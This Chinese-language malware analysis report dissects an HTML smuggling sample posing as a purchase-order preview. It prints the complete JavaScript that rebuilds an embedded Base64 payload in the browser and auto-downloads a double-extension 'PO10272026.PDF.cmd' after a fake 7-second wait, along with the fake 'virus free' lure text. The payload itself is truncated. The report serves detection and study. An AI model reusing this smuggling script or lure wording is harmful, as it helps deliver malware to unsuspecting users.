# [sample] HTMLSmuggling_PO10272026_c5f48ff4（采购单主题离线 HTML 走私样本：7 秒假进度等待、绿色无毒扫描背书与双扩展名 `PO10272026.PDF.cmd` 自动落盘剖析）

* **攻击类型**：其他用户行为诱骗（浏览器端离线 HTML 走私与双扩展名文件执行诱导） · 以企业采购单（`PO10272026`）文档预览失败为诱饵，全程零外联请求，先以 7 秒加载动画营造合规离线预览假象，随后在浏览器内存中将 Base64 拼装为双扩展名文件 `PO10272026.PDF.cmd` 自动下载，并借助绿色“已扫描无毒”徽章与文件夹引导话术诱导受害者前往下载目录双击运行
* **活跃时间与地区**：2026-10-27 首次在野捕获（MalwareBazaar 平台入库） · 未限定单一国家或地区（面向使用英语办公界面及 Windows 桌面浏览器的企业采购/财务人员） · 样本文件大小 `1,443,205` 字节（自包含离线 HTML，内嵌解码后 `1,075,200` 字节 `.NET` PE 载荷）；原归档档案未披露具体受害机构数量与经济损失
* **涉事软件与样本**：
  * **恶意载体与投递文件名**：离线 HTML 走私页面 `PO10272026.PDF.html`（页面标题 `<title>Preparing your file</title>`）
  * **浏览器走私落盘文件名**：`PO10272026.PDF.cmd`（双扩展名伪装采购单 PDF，内嵌 Base64 实际解码为 `1,075,200` 字节 Windows `.NET Framework v4.5` PE 可执行体，内含伪装程序集元数据 `nmSt.exe` / `Aramian Systems` / `#Air Traffic Approach Control System`，SHA-256：`cd8c09de104bfd42f51d80b1699da8e4b1ce69aa06d7a5577c66cd44772e78b9`）
  * **恶意家族与平台**：`HTMLSmuggling-InvoiceCmd` / Web（面向 Windows 宿主环境）
  * **网络与域名特征**：纯离线自包含走私页面，JavaScript 中无任何外部 HTTP/HTTPS 下载 URL，也无密码输入框
  * **SHA-256**：`c5f48ff4c63352fbdb364ac2fda6a5743d0a00ea868d4dba4ce239b1bc08d272`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/HTMLSmuggling-InvoiceCmd_c5f48ff4c633_c5f48ff4c63352fbdb364ac2fda6a5743d0a00ea868d4dba4ce239b1bc08d272.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/HTMLSmuggling-InvoiceCmd_c5f48ff4c63352fb.html`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：采购单 HTML 投递与 7 秒拟真“离线预览准备中”等待界面

* **行为序列与强迫交互**：
  1. 攻击者以企业采购订单（Purchase Order，文件名 `PO10272026.PDF.html`）为诱饵通过邮件或链接投递该 HTML 走私文件，利用前缀 `.PDF` 与常见单据编号降低收件人戒心，并绕过仅拦截传统可执行附件的邮件安全网关。
  2. 受害者在浏览器中打开该本地 HTML 文件后，页面立即渲染浅灰渐变背景下的居中白色卡片（`#state-pending`），展示蓝紫色旋转加载环（`.spinner`）、横向滑动进度条（`.progress-bar`）及动态省略号提示，谎称“在线预览不可用，正在准备离线视图，请稍候”。
  3. 页面刻意设置长达 `7000` 毫秒（7 秒）的延迟定时器，模拟后台文档渲染与安全扫描耗时，使受害者产生“系统正在安全转码文档”的心理预期，为后续自动下载做好信任铺垫。
* **真实诱骗原话 / 界面文案**：

> **【网页等待态卡片界面文案（`#state-pending`）】**
> * 浏览器标签标题：`"Preparing your file"`（英语：“正在准备您的文件”）
> * 等待态主标题：`"Online preview unavailable"`（英语：“在线预览不可用”）
> * 等待态副标题：`"Preparing your offline view, please wait..."`（英语：“正在准备您的离线视图，请稍候...”）

#### 阶段 2：零外联浏览器内存走私拼装与双扩展名文件自动落盘

* **行为序列与强迫交互**：
  1. 在 7 秒倒计时期间或触发回调时，页面内置的匿名自执行脚本（IIFE）直接读取长达 `1.43 MB` 的硬编码 Base64 字符串常量 `b64`（以 `TVqQAAM...` 开头），在客户端浏览器内存中通过 `atob()` 与 `Uint8Array` 还原为 `1,075,200` 字节二进制对象，全程不产生任何外部 HTTP/HTTPS 网络请求。
  2. 脚本以 MIME 类型 `'application/octet-stream'` 构造 `Blob` 并调用 `URL.createObjectURL(blob)` 生成本地对象 URL，动态创建隐藏 `<a>` 标签设置属性 `a.download = "PO10272026.PDF.cmd"`。
  3. 达到 `7000` 毫秒后，脚本自动执行 `a.click()` 触发浏览器将双扩展名可执行文件 `PO10272026.PDF.cmd` 写入本地“下载（Downloads）”目录，并在 `1500` 毫秒后调用 `URL.revokeObjectURL(url)` 销毁临时对象引用。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段额外系统提示话术（下载动作由 `setTimeout(..., 7000)` 静默驱动 `a.click()` 自动发起）。

#### 阶段 3：伪造绿色“已扫描确认无毒”徽章并指导前往下载目录双击运行

* **行为序列与强迫交互**：
  1. 自动下载触发瞬间，脚本为 `#state-pending` 添加 `.hidden` 类并移除 `#state-done` 的 `.hidden` 类，将界面卡片无缝切换为成功态。
  2. 成功态顶部图标转为绿色圆形光晕包裹的黄色文件夹下载图标（`.folder-icon`），下方以醒目绿色胶囊徽章（`.badge`）展示伪造的安全认证背书 `"File scanned and confirmed virus free"`，刻意打消受害者对浏览器的可疑下载警示或 `.cmd` 异常文件的警惕。
  3. 卡片底部以虚线边框提示框（`.hint`）配合小号文件夹图标给出明确行动指令，引导受害者打开系统「Downloads（下载）」目录查找并双击打开刚落盘的 `PO10272026.PDF.cmd`（在 Windows 默认隐藏已知文件扩展名环境下容易被误认作 `.PDF` 文档或脚本触发载荷执行）。
* **真实诱骗原话 / 界面文案**：

> **【网页完成态卡片与假杀毒背书文案（`#state-done`）】**
> * 完成态主标题：`"Your file is ready"`（英语：“您的文件已准备就绪”）
> * 完成态副标题：`"The offline preview is being downloaded to your device."`（英语：“离线预览文件正在下载至您的设备。”）
> * 绿色对勾假安全扫描徽章：`"File scanned and confirmed virus free"`（英语：“文件已扫描并确认无病毒”）
> * 下载目录打开指引：`"Go to your Downloads folder to view the file."`（英语：“请前往您的「下载」文件夹查看该文件。”）

---

### 真实样本静态逆向与代码对抗特征

* **网页结构与拟真诱导组件**：
  * 全文件大小 `1,443,205` 字节（`291` 行纯文本 HTML/CSS/JS），无任何外部 CDN 样式、脚本或远程文件 URL，同时将高仿文档准备状态（`#state-pending`）与假杀毒完成状态（`#state-done`）直接封装于本地 DOM：
```html
<div id="state-done" class="hidden">
    ...
    <h1 class="title">Your file is ready</h1>
    <p class="subtitle">The offline preview is being downloaded to your device.</p>
    <div class="badge">
        <svg ...><path d="M20 6 9 17l-5-5"/></svg>
        File scanned and confirmed virus free
    </div>
    <div class="hint">
        <svg class="hint-folder" ...>...</svg>
        Go to your <strong>Downloads</strong> folder to view the file.
    </div>
</div>
```
* **客户端内存 `Blob` 走私与 7 秒延迟触发逻辑**：
  * 载荷字符串 `b64` 直接以 `TVqQAAM...`（PE 魔数 `MZ`）硬编码于 `<script>` 中，经 7 秒延迟后自动拼装 `PO10272026.PDF.cmd` 触发落盘并回收 Object URL：
```javascript
(function() {
    const b64 = "TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAg...";
    const byteCharacters = atob(b64);
    const byteNumbers = new Array(byteCharacters.length);
    for (let i = 0; i < byteCharacters.length; i++) {
        byteNumbers[i] = byteCharacters.charCodeAt(i);
    }
    const byteArray = new Uint8Array(byteNumbers);
    const blob = new Blob([byteArray], {type: 'application/octet-stream'});
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = "PO10272026.PDF.cmd";
    document.body.appendChild(a);

    setTimeout(function() {
        a.click();
        document.getElementById('state-pending').classList.add('hidden');
        document.getElementById('state-done').classList.remove('hidden');
        setTimeout(function() { URL.revokeObjectURL(url); }, 1500);
    }, 7000);
})();
```
* **内嵌 `b64` 解码 PE 二进制静态实证**：
  * 对 HTML 中 `b64` 字段完整解码后得到 `1,075,200` 字节 `.NET Framework v4.5` PE32 可执行文件（SHA-256：`cd8c09de104bfd42f51d80b1699da8e4b1ce69aa06d7a5577c66cd44772e78b9`，无尾部覆盖层数据），仅包含 `.text`（`1,072,128` 字节）、`.rsrc`（`2,048` 字节）与 `.reloc`（`512` 字节）三个标准节区；全文件香农熵高达 `7.7896`，其外部程序集名称与界面资源伪装为航空管制仿真工具元数据（`nmSt.exe` / `Aramian Systems` / `#Air Traffic Approach Control System` / `AirTrafficShiftReport`），通过高熵封装掩盖真实内嵌载荷。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇依据原样本归档记录及本地落盘 HTML 实样完整源码与内嵌载荷静态逆向整理）。
* **真实下载样本**：
  * **来源池**：`live_malwarebazaar`（首次捕获日期 `2026-10-27`，原始样本名 `PO10272026.PDF.html`）
  * **SHA-256**：`c5f48ff4c63352fbdb364ac2fda6a5743d0a00ea868d4dba4ce239b1bc08d272`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/HTMLSmuggling-InvoiceCmd_c5f48ff4c633_c5f48ff4c63352fbdb364ac2fda6a5743d0a00ea868d4dba4ce239b1bc08d272.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/HTMLSmuggling-InvoiceCmd_c5f48ff4c63352fb.html`
  * **关联本地历史归档路径**：`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\c5f48ff4c63352fb\c5f48ff4c63352fbdb364ac2fda6a5743d0a00ea868d4dba4ce239b1bc08d272.html`；`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\c5f48ff4c63352fbdb364ac2fda6a5743d0a00ea868d4dba4ce239b1bc08d272.zip`（归档解压密码 `infected`）
